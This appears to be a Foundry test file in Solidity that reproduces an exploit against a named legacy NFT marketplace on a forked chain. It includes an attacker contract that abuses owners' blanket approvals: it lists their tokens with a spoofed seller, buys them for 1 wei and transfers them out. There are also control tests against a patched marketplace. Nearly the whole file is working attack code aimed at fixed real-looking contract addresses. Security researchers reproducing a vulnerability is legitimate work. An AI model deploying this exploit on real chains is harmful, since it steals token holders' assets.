// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
    function envString(string calldata name) external returns (string memory);
    function envUint(string calldata name) external returns (uint256);
}

interface IERC721 {
    function ownerOf(uint256) external view returns (address);
    function isApprovedForAll(address, address) external view returns (bool);
    function transferFrom(address, address, uint256) external;
}

interface IMarket {
    function listItem(address,address,uint256,uint256) external;
    function buyItem(address,uint256) external payable;
}

interface ISafe { function masterCopy() external view returns (address); function getThreshold() external view returns (uint256); }

contract TestAttacker {
    address constant NFT = 0x4cb680a2589d742c30556e359a352f9C511EeF54;
    address constant LEGACY = 0x203B859Fc25E3b2A4E051B7524C7EC9733eA29E4;
    address constant BENEF = 0x9071CbbC6cF6AC7dE7cbAA5161878a6E3f902007;
    address immutable owner;
    constructor(address o) { owner = o; }
    function attackMany(uint256[] calldata ids) external payable {
        ISafe(BENEF).masterCopy();
        ISafe(BENEF).getThreshold();
        for (uint256 i; i < ids.length; i++) {
            address victim = IERC721(NFT).ownerOf(ids[i]);
            require(IERC721(NFT).isApprovedForAll(victim, LEGACY), "approval absent");
            IMarket(LEGACY).listItem(NFT, victim, ids[i], 1);
            IMarket(LEGACY).buyItem{value: 1}(NFT, ids[i]);
            IERC721(NFT).transferFrom(address(this), owner, ids[i]);
        }
    }
    receive() external payable {}
    function onERC721Received(address,address,uint256,bytes calldata) external pure returns (bytes4) { return 0x150b7a02; }
}

contract EX318FreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant NFT = 0x4cb680a2589d742c30556e359a352f9C511EeF54;
    address constant LEGACY = 0x203B859Fc25E3b2A4E051B7524C7EC9733eA29E4;
    address constant PATCHED = 0x2239cd9e6487ce40A74d589647Ed395f5c2092a1;
    address constant OWNER = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("RPC_URL"), vm.envUint("FORK_BLOCK"));
    }

    function test_exploit_tokens_8_10_batch_fresh() public {
        uint256[] memory ids = new uint256[](2);
        ids[0] = 8; ids[1] = 10;
        vm.prank(OWNER);
        TestAttacker atk = new TestAttacker(OWNER);
        vm.deal(address(atk), 1 ether);
        atk.attackMany{value: 2}(ids);
        require(IERC721(NFT).ownerOf(8) == OWNER, "token8 not stolen");
        require(IERC721(NFT).ownerOf(10) == OWNER, "token10 not stolen");
    }

    function test_control_patched_rejects_spoof() public {
        address victim = IERC721(NFT).ownerOf(8);
        bytes memory data = abi.encodeWithSignature("listItem(address,address,uint256,uint256)", NFT, victim, 8, 1);
        (bool ok,) = PATCHED.call(data);
        require(!ok, "patched marketplace accepted spoof");
    }

    function test_control_unapproved_owner_rejected() public {
        address owner1 = IERC721(NFT).ownerOf(1);
        require(!IERC721(NFT).isApprovedForAll(owner1, LEGACY), "unexpected approval");
        bytes memory data = abi.encodeWithSignature("listItem(address,address,uint256,uint256)", NFT, owner1, 1, 1);
        (bool ok,) = LEGACY.call(data);
        require(!ok, "legacy accepted unapproved victim");
    }
}
